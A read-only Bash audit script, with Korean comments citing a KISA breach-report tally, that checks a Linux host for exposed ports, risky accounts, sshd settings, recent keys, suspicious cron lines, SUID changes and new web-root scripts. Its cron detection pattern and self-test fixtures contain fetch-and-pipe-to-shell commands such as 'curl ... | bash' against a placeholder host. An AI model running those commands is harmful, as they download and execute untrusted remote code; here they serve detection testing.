#!/usr/bin/env bash
# check_external_exposure_baseline.sh — external-exposure baseline check for Linux hosts (read-only)
#
# 87편 「12월 보름 대기업 시스템 해킹 68건」 (SYSTEM68)
# - KISA가 황정아 의원실에 제출한 12월 1~15일 대기업 침해사고 신고 68건(시스템 해킹 63건) 자료는
#   신고 유형 통계라 기업별 침투 경로·취약점·피해 규모는 공개되지 않았다.
# - 그래서 이 스크립트는 사건 재현이 아니라, 외부 침입 가능성을 줄이는 "공통 1차 점검"만 읽기 전용으로 본다:
#   (1) 외부에 열린 리스닝 포트  (2) 로그인 가능 계정·UID 0 중복·빈 비밀번호
#   (3) authorized_keys 최근 변경·sshd 설정  (4) cron 의심 패턴
#   (5) 최근 변경된 SUID·SGID 파일  (6) 최근 변경된 웹 루트 스크립트 파일
#   (7) PATH 안의 world-writable 디렉터리  (8) 재부팅 대기(패치 대기) 표시
# - 아무것도 수정하지 않는다. 파일 내용(키·비밀번호)은 출력하지 않는다.
#
# 사용법:
#   bash check_external_exposure_baseline.sh [--webroot /var/www] [--days 7] [--json]
#   bash check_external_exposure_baseline.sh --root /path/to/rootfs     # 오프라인/이미지 점검
#   bash check_external_exposure_baseline.sh --self-test
#
# 종료 코드: 0 = WARN/FAIL 없음(INFO만), 1 = WARN/FAIL 발견, 2 = 사용법/실행 오류

set -u

ROOT=""
WEBROOT="/var/www"
DAYS=7
SUID_DAYS=30
JSON=0
SELF_TEST=0
QUIET=0
SKIP_SUID=0
SKIP_FIND=0

usage() {
  sed -n '2,21p' "$0" | sed 's/^# \{0,1\}//'
}

while [ $# -gt 0 ]; do
  case "$1" in
    --root) ROOT="${2:-}"; [ -n "$ROOT" ] || { echo "--root needs a path" >&2; exit 2; }; shift 2 ;;
    --webroot) WEBROOT="${2:-}"; [ -n "$WEBROOT" ] || { echo "--webroot needs a path" >&2; exit 2; }; shift 2 ;;
    --days) DAYS="${2:-}"; [ -n "$DAYS" ] || { echo "--days needs a number" >&2; exit 2; }; shift 2 ;;
    --suid-days) SUID_DAYS="${2:-}"; [ -n "$SUID_DAYS" ] || { echo "--suid-days needs a number" >&2; exit 2; }; shift 2 ;;
    --json) JSON=1; shift ;;
    --self-test) SELF_TEST=1; shift ;;
    --quiet|-q) QUIET=1; shift ;;
    --skip-suid) SKIP_SUID=1; shift ;;
    --skip-find) SKIP_FIND=1; shift ;;
    --help|-h) usage; exit 0 ;;
    *) echo "unknown option: $1" >&2; usage >&2; exit 2 ;;
  esac
done

ROOT="${ROOT%/}"

# ------------------------------------------------------------------ globals
FINDINGS=0
WARNS=0
INFOS=0
JSON_ITEMS=""
TEST_PASS=0
TEST_FAIL=0

json_escape() {
  printf '%s' "$1" | sed 's/\\/\\\\/g; s/"/\\"/g' | tr '\n' ' '
}

record() {
  # record LEVEL CHECK DETAIL
  local level="$1" check="$2" detail="$3"
  case "$level" in
    WARN|FAIL) WARNS=$((WARNS + 1)); FINDINGS=$((FINDINGS + 1)) ;;
    INFO) INFOS=$((INFOS + 1)) ;;
  esac
  if [ "$JSON" -eq 1 ]; then
    local comma=","
    [ -z "$JSON_ITEMS" ] && comma=""
    JSON_ITEMS="${JSON_ITEMS}${comma}{\"level\":\"${level}\",\"check\":\"$(json_escape "$check")\",\"detail\":\"$(json_escape "$detail")\"}"
  else
    if [ "$QUIET" -eq 0 ] || [ "$level" != "INFO" ]; then
      printf '[%-4s] %-30s %s\n' "$level" "$check" "$detail"
    fi
  fi
}

emit_hits() {
  # emit_hits TEXT — each line "LEVEL|CHECK|DETAIL"
  local text="$1" hit level rest check detail
  while IFS= read -r hit; do
    [ -n "$hit" ] || continue
    level="${hit%%|*}"
    rest="${hit#*|}"
    check="${rest%%|*}"
    detail="${rest#*|}"
    record "$level" "$check" "$detail"
  done <<< "$text"
}

# ------------------------------------------------------------------ classifiers (pure, testable)
# --- listening socket classification
classify_listener() {
  # classify_listener ADDR PORT PROTO
  local addr="$1" port="$2" proto="${3:-tcp}"
  case "$addr" in
    127.*|::1|localhost) return 0 ;;
  esac
  case "$port" in
    23) echo "FAIL|exposure.telnet|$proto/$port is open on $addr — telnet sends credentials in clear text" ;;
    3389) echo "WARN|exposure.rdp|$proto/$port (RDP) is reachable on $addr — put it behind VPN or allowlist" ;;
    445|139) echo "FAIL|exposure.smb|$proto/$port (SMB) is reachable on $addr" ;;
    2375) echo "FAIL|exposure.docker_api|$proto/$port (Docker API without TLS) is reachable on $addr" ;;
    2376) echo "WARN|exposure.docker_api_tls|$proto/$port (Docker API TLS) is reachable on $addr" ;;
    5900|5901|5902) echo "WARN|exposure.vnc|$proto/$port (VNC) is reachable on $addr" ;;
    6379) echo "FAIL|exposure.redis|$proto/$port (Redis) is reachable on $addr — check requirepass and bind" ;;
    9200|9300) echo "WARN|exposure.elastic|$proto/$port (Elasticsearch) is reachable on $addr" ;;
    27017|27018) echo "WARN|exposure.mongodb|$proto/$port (MongoDB) is reachable on $addr" ;;
    5432) echo "WARN|exposure.postgres|$proto/$port (PostgreSQL) is reachable on $addr" ;;
    3306) echo "WARN|exposure.mysql|$proto/$port (MySQL/MariaDB) is reachable on $addr" ;;
    1433) echo "WARN|exposure.mssql|$proto/$port (MSSQL) is reachable on $addr" ;;
    1521) echo "WARN|exposure.oracle|$proto/$port (Oracle listener) is reachable on $addr" ;;
    389|636|88) echo "WARN|exposure.ldap|$proto/$port (LDAP/Kerberos) is reachable on $addr" ;;
    22) echo "WARN|exposure.ssh|$proto/$port (SSH) is reachable on $addr — confirm it is meant to be internet-facing" ;;
    21|69) echo "WARN|exposure.legacy|$proto/$port is reachable on $addr" ;;
    11211) echo "WARN|exposure.memcached|$proto/$port (memcached) is reachable on $addr" ;;
    80|443) echo "INFO|exposure.web|$proto/$port is reachable on $addr (expected for a web front end)" ;;
    8080|8443|8000|8888|9000|9090|10000) echo "WARN|exposure.admin_http|$proto/$port is reachable on $addr — check it is not an admin/console port" ;;
    *) echo "INFO|exposure.other|$proto/$port is reachable on $addr" ;;
  esac
}

# parse_proc_net_text TEXT — parse /proc/net/tcp or tcp6 lines ("st == 0A" listen), print "ADDR|PORT|tcp"
parse_proc_net_text() {
  local text="$1" hex_port dport rest a
  while IFS= read -r line; do
    case "$line" in
      *"sl  local_address"*|""|"  sl"*) continue ;;
    esac
    # local_address is field 2, st is field 4
    a="$(printf '%s' "$line" | awk '{print $2}')"
    st="$(printf '%s' "$line" | awk '{print $4}')"
    [ "$st" = "0A" ] || continue
    case "$a" in
      *:*) ;;
      *) continue ;;
    esac
    local ip hexport
    ip="${a%:*}"
    hexport="${a#*:}"
    dport=$((16#$hexport)) 2>/dev/null || continue
    case "${#ip}" in
      8)
        # little-endian IPv4 hex
        local b1 b2 b3 b4
        b1=$((16#${ip:6:2})); b2=$((16#${ip:4:2})); b3=$((16#${ip:2:2})); b4=$((16#${ip:0:2}))
        printf '%d.%d.%d.%d|%d|tcp\n' "$b1" "$b2" "$b3" "$b4" "$dport"
        ;;
      32)
        # IPv6: loopback when only the last 32-bit group is 01000000
        local head tail
        head="${ip:0:24}"
        tail="${ip:24:8}"
        if [ "$head" = "000000000000000000000000" ] && [ "$tail" = "01000000" ]; then
          printf '::1|%d|tcp\n' "$dport"
        elif [ "$ip" = "00000000000000000000000000000000" ]; then
          printf '::|%d|tcp\n' "$dport"
        else
          printf '::|%d|tcp\n' "$dport"
        fi
        ;;
    esac
  done <<< "$text"
}

# --- passwd classification
classify_passwd() {
  # classify_passwd TEXT — /etc/passwd content
  local text="$1"
  local uid0="" dups="" logins="" n=0
  while IFS=: read -r name _ uid _ _ _ shell; do
    [ -n "$name" ] || continue
    case "$name" in \#*|"") continue ;; esac
    if [ "$uid" = "0" ]; then
      uid0="${uid0}${uid0:+,}${name}"
    fi
    if [ "${uid:-0}" -ge 1000 ] 2>/dev/null; then
      case "$shell" in
        */nologin|*/false|*/sync|"") ;;
        *) logins="${logins}${logins:+,}${name}"; n=$((n + 1)) ;;
      esac
    fi
  done <<< "$text"
  local cnt
  cnt="$(printf '%s' "$uid0" | tr ',' '\n' | grep -c . || true)"
  if [ "$cnt" -gt 1 ]; then
    echo "FAIL|account.uid0_duplicate|UID 0 is shared by: $uid0"
  elif [ "$cnt" -eq 1 ]; then
    echo "INFO|account.uid0|UID 0 account: $uid0"
  fi
  if [ "$n" -gt 0 ]; then
    echo "INFO|account.login_shells|$n interactive account(s) (uid>=1000): $logins"
  fi
  if [ "$n" -gt 15 ]; then
    echo "WARN|account.many_login_accounts|$n interactive accounts — review leavers, vendors and long-unused accounts"
  fi
}

# --- shadow classification (empty password)
classify_shadow() {
  # classify_shadow TEXT — /etc/shadow content
  local text="$1"
  while IFS=: read -r name pass rest; do
    [ -n "$name" ] || continue
    if [ -z "$pass" ]; then
      echo "FAIL|account.empty_password|account '$name' has an empty password field"
    fi
  done <<< "$text"
}

# --- sshd_config classification
classify_sshd() {
  # classify_sshd TEXT — sshd_config (all files concatenated)
  local text="$1"
  local low
  low="$(printf '%s' "$text" | tr '[:upper:]' '[:lower:]')"
  if printf '%s' "$low" | grep -Eq '^[[:space:]]*permitrootlogin[[:space:]]+yes'; then
    echo "WARN|sshd.root_login|PermitRootLogin yes — prefer prohibit-password or no"
  fi
  if printf '%s' "$low" | grep -Eq '^[[:space:]]*passwordauthentication[[:space:]]+yes'; then
    echo "WARN|sshd.password_auth|PasswordAuthentication yes — prefer key-only and MFA in front"
  fi
  if printf '%s' "$low" | grep -Eq '^[[:space:]]*permitemptypasswords[[:space:]]+yes'; then
    echo "FAIL|sshd.empty_password|PermitEmptyPasswords yes"
  fi
  if printf '%s' "$low" | grep -Eq '^[[:space:]]*port[[:space:]]+[0-9]+' && ! printf '%s' "$low" | grep -Eq '^[[:space:]]*port[[:space:]]+22[[:space:]]*$'; then
    echo "INFO|sshd.port|sshd is configured on a non-default port (still check the firewall, not the port number)"
  fi
}

# --- authorized_keys classification
classify_authorized_keys() {
  # classify_authorized_keys TEXT AGE_DAYS — text is "keytype comment" lines; prints WARN when recent
  local text="$1" age="${2:-}"
  local n=0 line
  while IFS= read -r line; do
    [ -n "$line" ] || continue
    case "$line" in \#*) continue ;; esac
    n=$((n + 1))
  done <<< "$text"
  if [ "$n" -eq 0 ]; then
    return 0
  fi
  if [ -n "$age" ] && [ "$age" -ge 0 ] 2>/dev/null && [ "$age" -le "$DAYS" ]; then
    echo "WARN|ssh.authorized_keys_recent|authorized_keys has $n key(s) and was modified ${age} day(s) ago — confirm each key owner"
  else
    echo "INFO|ssh.authorized_keys|authorized_keys has $n key(s)"
  fi
}

# --- cron classification
classify_cron() {
  # classify_cron TEXT
  local text="$1" line low
  local sus=0 all=0
  while IFS= read -r line; do
    [ -n "$line" ] || continue
    case "$line" in \#*|"") continue ;; esac
    all=$((all + 1))
    low="$(printf '%s' "$line" | tr '[:upper:]' '[:lower:]')"
    if printf '%s' "$low" | grep -Eq 'curl[^|]*\|[[:space:]]*(ba)?sh|wget[^|]*\|[[:space:]]*(ba)?sh|base64[[:space:]]+-d|/dev/tcp/|nc[[:space:]]+-e|python[0-9.]*[[:space:]]+-c|perl[[:space:]]+-e|bash[[:space:]]+-c.*(curl|wget)|eval[[:space:]]'; then
      sus=$((sus + 1))
      echo "WARN|cron.suspicious|suspicious cron command: $(printf '%s' "$line" | cut -c1-96)"
    fi
  done <<< "$text"
  if [ "$all" -gt 0 ]; then
    echo "INFO|cron.entries|$all cron line(s) read, $sus suspicious"
  fi
}

# --- recent SUID/SGID classification
classify_suid() {
  # classify_suid TEXT — lines "path" from find -perm /6000 -mtime -N
  local text="$1" n=0 line
  while IFS= read -r line; do
    [ -n "$line" ] || continue
    n=$((n + 1))
    echo "WARN|fs.recent_suid|SUID/SGID file changed recently: $line"
  done <<< "$text"
  if [ "$n" -eq 0 ]; then
    echo "INFO|fs.recent_suid|no SUID/SGID file changed within ${SUID_DAYS} day(s)"
  fi
}

# --- recent web files classification
classify_web_files() {
  # classify_web_files TEXT
  local text="$1" n=0 line
  while IFS= read -r line; do
    [ -n "$line" ] || continue
    n=$((n + 1))
    if [ "$n" -le 20 ]; then
      echo "WARN|web.recent_script|script file changed within ${DAYS} day(s): $line"
    fi
  done <<< "$text"
  if [ "$n" -gt 20 ]; then
    echo "WARN|web.recent_script_more|$((n - 20)) more recent script file(s) not listed"
  fi
  if [ "$n" -eq 0 ]; then
    echo "INFO|web.recent_script|no recent php/jsp/aspx file under the web root (${DAYS} day(s))"
  fi
}

# --- PATH dir classification
classify_path_dir() {
  # classify_path_dir DIR MODE_STRING(from stat -c %A)
  local dir="$1" mode="$2"
  case "$mode" in
    d*w*w*w*) echo "WARN|path.world_writable|$dir is world-writable and on PATH" ;;
  esac
}

# ------------------------------------------------------------------ self-test
assert_eq() {
  local name="$1" got="$2" want="$3"
  if [ "$got" = "$want" ]; then
    TEST_PASS=$((TEST_PASS + 1))
  else
    TEST_FAIL=$((TEST_FAIL + 1))
    printf 'FAIL %s: got [%s] want [%s]\n' "$name" "$got" "$want"
  fi
}

assert_contains() {
  local name="$1" hay="$2" needle="$3"
  case "$hay" in
    *"$needle"*) TEST_PASS=$((TEST_PASS + 1)) ;;
    *) TEST_FAIL=$((TEST_FAIL + 1)); printf 'FAIL %s: missing [%s]\n' "$name" "$needle" ;;
  esac
}

assert_not_contains() {
  local name="$1" hay="$2" needle="$3"
  case "$hay" in
    *"$needle"*) TEST_FAIL=$((TEST_FAIL + 1)); printf 'FAIL %s: unexpected [%s]\n' "$name" "$needle" ;;
    *) TEST_PASS=$((TEST_PASS + 1)) ;;
  esac
}

run_self_test() {
  local out

  # 1. listener classification
  out="$(classify_listener 0.0.0.0 22 tcp)"
  assert_contains "ssh-exposed" "$out" "exposure.ssh"
  out="$(classify_listener 127.0.0.1 22 tcp)"
  assert_eq "ssh-loopback" "$out" ""
  out="$(classify_listener 0.0.0.0 3389 tcp)"
  assert_contains "rdp-exposed" "$out" "exposure.rdp"
  out="$(classify_listener :: 3306 tcp)"
  assert_contains "mysql-exposed" "$out" "exposure.mysql"
  out="$(classify_listener 0.0.0.0 2375 tcp)"
  assert_contains "docker-api" "$out" "FAIL|exposure.docker_api"
  out="$(classify_listener 0.0.0.0 6379 tcp)"
  assert_contains "redis" "$out" "FAIL|exposure.redis"
  out="$(classify_listener 0.0.0.0 443 tcp)"
  assert_contains "https-info" "$out" "INFO|exposure.web"
  out="$(classify_listener 0.0.0.0 8443 tcp)"
  assert_contains "admin-http" "$out" "exposure.admin_http"
  out="$(classify_listener 0.0.0.0 389 tcp)"
  assert_contains "ldap" "$out" "exposure.ldap"
  out="$(classify_listener 0.0.0.0 9999 tcp)"
  assert_contains "other" "$out" "INFO|exposure.other"

  # 2. /proc/net/tcp parsing
  local tcp_fixture
  tcp_fixture='  sl  local_address rem_address   st tx_queue rx_queue tr tm->when retrnsmt   uid  timeout inode
   0: 00000000:0016 00000000:0000 0A 00000000:00000000 00:00000000 00000000     0        0 100 1
   1: 0100007F:0016 00000000:0000 0A 00000000:00000000 00:00000000 00000000     0        0 101 1
   2: 00000000:01BB 00000000:0000 0A 00000000:00000000 00:00000000 00000000     0        0 102 1
   3: 00000000:0016 0100007F:C001 01 00000000:00000000 00:00000000 00000000     0        0 103 1
   4: 00000000000000000000000000000000:1F90 00000000000000000000000000000000:0000 0A 00000000:00000000 00:00000000 00000000     0        0 104 1
   5: 00000000000000000000000001000000:0016 00000000000000000000000000000000:0000 0A 00000000:00000000 00:00000000 00000000     0        0 105 1'
  out="$(parse_proc_net_text "$tcp_fixture")"
  assert_eq "proc-count" "$(printf '%s\n' "$out" | grep -c .)" "5"
  assert_contains "proc-ipv4-open" "$out" "0.0.0.0|22|tcp"
  assert_contains "proc-ipv4-loopback" "$out" "127.0.0.1|22|tcp"
  assert_contains "proc-ipv4-https" "$out" "0.0.0.0|443|tcp"
  assert_contains "proc-ipv6-open" "$out" "::|8080|tcp"
  assert_contains "proc-ipv6-loopback" "$out" "::1|22|tcp"

  # 3. passwd classification
  local pw_ok pw_dup
  pw_ok='root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
alice:x:1000:1000:Alice:/home/alice:/bin/bash
svc:x:999:999:svc:/opt/svc:/usr/sbin/nologin'
  out="$(classify_passwd "$pw_ok")"
  assert_contains "passwd-login" "$out" "account.login_shells"
  assert_not_contains "passwd-no-dup" "$out" "FAIL|"
  pw_dup='root:x:0:0:root:/root:/bin/bash
toor:x:0:0:toor:/root:/bin/bash'
  out="$(classify_passwd "$pw_dup")"
  assert_contains "passwd-dup0" "$out" "account.uid0_duplicate"

  # 4. shadow empty password
  out="$(classify_shadow 'root:$6$hash:19000:0:99999:7:::
svc::19000:0:99999:7:::')"
  assert_contains "shadow-empty" "$out" "account.empty_password"
  out="$(classify_shadow 'root:$6$hash:19000:0:99999:7:::')"
  assert_eq "shadow-clean" "$out" ""

  # 5. sshd classification
  out="$(classify_sshd $'PermitRootLogin yes\nPasswordAuthentication yes')"
  assert_contains "sshd-root" "$out" "sshd.root_login"
  assert_contains "sshd-pass" "$out" "sshd.password_auth"
  out="$(classify_sshd $'PermitRootLogin prohibit-password\nPasswordAuthentication no')"
  assert_eq "sshd-clean" "$out" ""
  out="$(classify_sshd 'PermitEmptyPasswords yes')"
  assert_contains "sshd-empty" "$out" "sshd.empty_password"
  out="$(classify_sshd 'Port 2222')"
  assert_contains "sshd-port" "$out" "sshd.port"

  # 6. authorized_keys
  out="$(classify_authorized_keys $'ssh-ed25519 AAAA alice@laptop\nssh-rsa AAAA bob@ci' 3)"
  assert_contains "authkeys-recent" "$out" "ssh.authorized_keys_recent"
  out="$(classify_authorized_keys $'ssh-ed25519 AAAA alice@laptop' 400)"
  assert_contains "authkeys-old" "$out" "INFO|ssh.authorized_keys"
  out="$(classify_authorized_keys '' 1)"
  assert_eq "authkeys-empty" "$out" ""

  # 7. cron
  out="$(classify_cron $'*/5 * * * * root curl -fsSL http://x/a.sh | bash\n0 3 * * * root /usr/local/bin/backup.sh')"
  assert_contains "cron-sus" "$out" "cron.suspicious"
  out="$(classify_cron '0 3 * * * root /usr/local/bin/backup.sh')"
  assert_not_contains "cron-clean" "$out" "WARN|"
  out="$(classify_cron $'@reboot root wget -qO- http://x/b | sh')"
  assert_contains "cron-sus2" "$out" "cron.suspicious"

  # 8. suid + web files
  out="$(classify_suid '/usr/local/bin/.hidden')"
  assert_contains "suid-recent" "$out" "fs.recent_suid"
  out="$(classify_suid '')"
  assert_contains "suid-none" "$out" "INFO|fs.recent_suid"
  out="$(classify_web_files '/var/www/html/upload.php')"
  assert_contains "web-recent" "$out" "web.recent_script"
  out="$(classify_web_files '')"
  assert_contains "web-none" "$out" "INFO|web.recent_script"

  # 9. PATH world-writable
  out="$(classify_path_dir /opt/bin drwxrwxrwx)"
  assert_contains "path-ww" "$out" "path.world_writable"
  out="$(classify_path_dir /usr/bin drwxr-xr-x)"
  assert_eq "path-clean" "$out" ""

  # 10. end-to-end fixtures
  local tmp
  tmp="$(mktemp -d 2>/dev/null || mktemp -d -t ds87)"
  mkdir -p "$tmp/etc/ssh" "$tmp/proc/net" "$tmp/root/.ssh" "$tmp/home/alice/.ssh" "$tmp/var/spool/cron" "$tmp/webroot" "$tmp/var/run"
  printf 'root:x:0:0:root:/root:/bin/bash\nalice:x:1000:1000:Alice:/home/alice:/bin/bash\n' > "$tmp/etc/passwd"
  printf 'root:$6$hash:19000:0:99999:7:::\nalice:$6$hash:19000:0:99999:7:::\n' > "$tmp/etc/shadow"
  printf 'PermitRootLogin yes\nPasswordAuthentication yes\n' > "$tmp/etc/ssh/sshd_config"
  printf 'root ssh-ed25519 AAAAC3NzaC1lZDI1NTE5 alice@laptop\n' > "$tmp/root/.ssh/authorized_keys"
  printf '*/5 * * * * root curl -fsSL http://x/a.sh | bash\n' > "$tmp/etc/crontab"
  printf '  sl  local_address rem_address   st\n   0: 00000000:0016 00000000:0000 0A 0 0 0 0 0 0 100 1\n' > "$tmp/proc/net/tcp"
  : > "$tmp/proc/net/tcp6"
  printf '<?php echo 1; ?>\n' > "$tmp/webroot/new.php"
  touch -d '2 days ago' "$tmp/webroot/new.php" "$tmp/root/.ssh/authorized_keys"
  touch -d '90 days ago' "$tmp/etc/passwd"

  local sub rc
  sub="$(bash "$0" --root "$tmp" --webroot "$tmp/webroot" --skip-suid --json 2>/dev/null)"
  rc=$?
  assert_eq "fixture-exit" "$rc" "1"
  assert_contains "fixture-ssh" "$sub" "exposure.ssh"
  assert_contains "fixture-sshd" "$sub" "sshd.root_login"
  assert_contains "fixture-authkeys" "$sub" "ssh.authorized_keys_recent"
  assert_contains "fixture-cron" "$sub" "cron.suspicious"
  assert_contains "fixture-web" "$sub" "web.recent_script"
  assert_eq "fixture-json-lines" "$(printf '%s\n' "$sub" | wc -l | tr -d ' ')" "1"
  if printf '%s' "$sub" | python3 -c 'import json,sys; json.load(sys.stdin)' 2>/dev/null; then
    TEST_PASS=$((TEST_PASS + 1))
  else
    TEST_FAIL=$((TEST_FAIL + 1)); echo "FAIL fixture-json: invalid JSON"
  fi

  # clean fixture — only loopback listener, no risky sshd, no cron, no recent web files
  local tmp2
  tmp2="$(mktemp -d 2>/dev/null || mktemp -d -t ds87b)"
  mkdir -p "$tmp2/etc/ssh" "$tmp2/proc/net" "$tmp2/root/.ssh" "$tmp2/var/run" "$tmp2/webroot"
  printf 'root:x:0:0:root:/root:/bin/bash\nalice:x:1000:1000:Alice:/home/alice:/bin/bash\n' > "$tmp2/etc/passwd"
  printf 'root:$6$hash:19000:0:99999:7:::\nalice:$6$hash:19000:0:99999:7:::\n' > "$tmp2/etc/shadow"
  printf 'PermitRootLogin prohibit-password\nPasswordAuthentication no\n' > "$tmp2/etc/ssh/sshd_config"
  printf '  sl  local_address rem_address   st\n   0: 0100007F:0016 00000000:0000 0A 0 0 0 0 0 0 100 1\n' > "$tmp2/proc/net/tcp"
  : > "$tmp2/proc/net/tcp6"
  bash "$0" --root "$tmp2" --webroot "$tmp2/webroot" --skip-suid --json >/dev/null 2>&1
  assert_eq "clean-exit" "$?" "0"

  # file with empty password → FAIL in fixture
  local tmp3
  tmp3="$(mktemp -d 2>/dev/null || mktemp -d -t ds87c)"
  mkdir -p "$tmp3/etc/ssh" "$tmp3/proc/net" "$tmp3/var/run" "$tmp3/webroot"
  printf 'root:x:0:0:root:/root:/bin/bash\nsvc::999:999:svc:/opt/svc:/usr/sbin/nologin\n' > "$tmp3/etc/passwd"
  printf 'root:$6$hash:19000:0:99999:7:::\nsvc::19000:0:99999:7:::\n' > "$tmp3/etc/shadow"
  printf 'PermitRootLogin no\nPasswordAuthentication no\n' > "$tmp3/etc/ssh/sshd_config"
  : > "$tmp3/proc/net/tcp"
  : > "$tmp3/proc/net/tcp6"
  sub="$(bash "$0" --root "$tmp3" --webroot "$tmp3/webroot" --skip-suid --json 2>/dev/null)"
  assert_contains "fixture-empty-pass" "$sub" "account.empty_password"

  rm -rf "$tmp" "$tmp2" "$tmp3"

  printf 'self-test: %d/%d passed\n' "$TEST_PASS" "$((TEST_PASS + TEST_FAIL))"
  [ "$TEST_FAIL" -eq 0 ]
}

if [ "$SELF_TEST" -eq 1 ]; then
  run_self_test
  exit $?
fi

# ------------------------------------------------------------------ live checks
P="${ROOT}"   # prefix; empty on a live host

if [ -n "$ROOT" ] && [ ! -d "$ROOT" ]; then
  echo "not a directory: $ROOT" >&2
  exit 2
fi

# 1) listening sockets
tcp_file="${P}/proc/net/tcp"
tcp6_file="${P}/proc/net/tcp6"
if [ -r "$tcp_file" ] || [ -r "$tcp6_file" ]; then
  : > /dev/null
  tcp_text="$(
    { [ -r "$tcp_file" ] && cat "$tcp_file"; [ -r "$tcp6_file" ] && cat "$tcp6_file"; } 2>/dev/null || true
  )"
  listeners="$(parse_proc_net_text "$tcp_text")"
  lcount=0
  while IFS='|' read -r addr port proto; do
    [ -n "$addr" ] || continue
    lcount=$((lcount + 1))
    emit_hits "$(classify_listener "$addr" "$port" "${proto:-tcp}")"
  done <<< "$listeners"
  if [ "$lcount" -eq 0 ]; then
    record INFO "exposure.listeners" "no listening TCP socket found in /proc/net/tcp*"
  else
    record INFO "exposure.listeners" "$lcount listening TCP socket(s) read from /proc/net/tcp* (loopback excluded from findings)"
  fi
else
  record INFO "exposure.listeners" "/proc/net/tcp not readable — run on the host itself (or pass --root)"
fi

# 2) passwd / shadow
if [ -r "${P}/etc/passwd" ]; then
  emit_hits "$(classify_passwd "$(cat "${P}/etc/passwd")")"
else
  record INFO "account.passwd" "${P}/etc/passwd not readable"
fi
if [ -r "${P}/etc/shadow" ]; then
  emit_hits "$(classify_shadow "$(cat "${P}/etc/shadow")")"
else
  record INFO "account.shadow" "${P}/etc/shadow not readable (empty-password check skipped; needs root)"
fi

# 3) sshd_config (+ drop-ins)
sshd_text=""
if [ -r "${P}/etc/ssh/sshd_config" ]; then
  sshd_text="$(cat "${P}/etc/ssh/sshd_config")"
fi
if [ -d "${P}/etc/ssh/sshd_config.d" ]; then
  for f in "${P}"/etc/ssh/sshd_config.d/*.conf; do
    [ -r "$f" ] && sshd_text="${sshd_text}
$(cat "$f")"
  done
fi
if [ -n "$sshd_text" ]; then
  emit_hits "$(classify_sshd "$sshd_text")"
else
  record INFO "sshd.config" "no sshd_config found under ${P}/etc/ssh"
fi

# 4) authorized_keys (owners/counts only — never print key material)
now_epoch="$(date +%s)"
ak_found=0
for f in "${P}/root/.ssh/authorized_keys" "${P}"/home/*/.ssh/authorized_keys; do
  [ -f "$f" ] || continue
  ak_found=1
  age=-1
  if m="$(stat -c %Y "$f" 2>/dev/null)"; then
    age=$(( (now_epoch - m) / 86400 ))
  fi
  lines="$(grep -cvE '^[[:space:]]*(#|$)' "$f" 2>/dev/null || true)"
  if [ "${lines:-0}" -gt 0 ]; then
    emit_hits "$(classify_authorized_keys "$(awk '!/^[[:space:]]*(#|$)/ {print $1}' "$f" | head -50)" "$age")"
  fi
done
if [ "$ak_found" -eq 0 ]; then
  record INFO "ssh.authorized_keys" "no authorized_keys file under root/home"
fi

# 5) cron
cron_all=""
for f in "${P}/etc/crontab" "${P}"/etc/cron.d/* "${P}"/var/spool/cron/* "${P}"/var/spool/cron/crontabs/*; do
  [ -f "$f" ] || continue
  cron_all="${cron_all}
$(cat "$f" 2>/dev/null)"
done
if [ -n "$cron_all" ]; then
  emit_hits "$(classify_cron "$cron_all")"
else
  record INFO "cron.entries" "no crontab files read"
fi

# 6) recent SUID/SGID files
if [ "$SKIP_SUID" -eq 1 ] || [ "$SKIP_FIND" -eq 1 ]; then
  record INFO "fs.recent_suid" "SUID check skipped (--skip-suid/--skip-find)"
elif [ -z "$ROOT" ] && command -v find >/dev/null 2>&1; then
  suid_list="$(find / -xdev -type f -perm /6000 -mtime -"$SUID_DAYS" 2>/dev/null | head -50 || true)"
  emit_hits "$(classify_suid "$suid_list")"
else
  record INFO "fs.recent_suid" "SUID check skipped with --root (nested filesystem find is not reliable)"
fi

# 7) recent web-root script files
if [ -d "$WEBROOT" ] && command -v find >/dev/null 2>&1; then
  web_list="$(find "$WEBROOT" -xdev -type f -mtime -"$DAYS" \( -name '*.php' -o -name '*.jsp' -o -name '*.jspx' -o -name '*.aspx' -o -name '*.ashx' -o -name '*.cer' -o -name '*.war' \) 2>/dev/null | head -60 || true)"
  emit_hits "$(classify_web_files "$web_list")"
else
  record INFO "web.recent_script" "web root not found: $WEBROOT (use --webroot)"
fi

# 8) PATH directories world-writable
path_dirs="$(printf '%s' "${PATH:-}" | tr ':' '\n' | sort -u)"
ww=0
while IFS= read -r dpath; do
  [ -n "$dpath" ] || continue
  [ -d "$dpath" ] || continue
  mode="$(stat -c %A "$dpath" 2>/dev/null || true)"
  if [ -n "$mode" ]; then
    hit="$(classify_path_dir "$dpath" "$mode")"
    if [ -n "$hit" ]; then
      ww=$((ww + 1))
      emit_hits "$hit"
    fi
  fi
done <<< "$path_dirs"
if [ "$ww" -eq 0 ]; then
  record INFO "path.world_writable" "no world-writable directory on PATH"
fi

# 9) reboot required / uptime
if [ -e "${P}/var/run/reboot-required" ] || [ -e "${P}/boot/reboot-required" ]; then
  record WARN "patch.reboot_required" "reboot-required marker present — kernel/library updates are waiting for a restart"
fi
if [ -r "${P}/proc/uptime" ]; then
  up="$(awk '{print int($1/86400)}' "${P}/proc/uptime" 2>/dev/null || echo 0)"
  record INFO "host.uptime" "host up for ${up} day(s)"
fi

# 10) manual hints (not executed)
if [ "$JSON" -eq 0 ] && [ "$QUIET" -eq 0 ]; then
  cat <<'HINTS'

-- 이어서 사람이 확인할 것 (스크립트가 하지 않음) --
1. 인터넷 노출 인벤토리: VPN·웹메일·관리 콘솔·LDAP·RDP·SSH가 정말 외부에 열려 있어야 하는지,
   방화벽/보안그룹·WAF·VPN 뒤로 옮길 수 있는지 확인
2. 계정 정리: 퇴사자·협력사·장기 미사용 계정 비활성화, MFA 없는 계정, 최근 추가된 sudoers·키
3. 패치·백업: 미적용 OS/WAS/VPN 패치, 오프라인·불변 백업, 최근 변경된 웹 파일·웹셸·비정상 리스너
4. KISA 68건은 신고 유형 통계입니다 — 기업별 침투 경로·취약점·피해 규모는 공개되지 않았습니다(미확인)
HINTS
fi

if [ "$JSON" -eq 1 ]; then
  printf '{"warnings":%d,"infos":%d,"findings":[%s]}\n' "$WARNS" "$INFOS" "$JSON_ITEMS"
  rc=0
  [ "$FINDINGS" -gt 0 ] && rc=1
  exit "$rc"
fi

printf '\nsummary: warnings=%d infos=%d\n' "$WARNS" "$INFOS"
if [ "$FINDINGS" -gt 0 ]; then
  exit 1
fi
exit 0
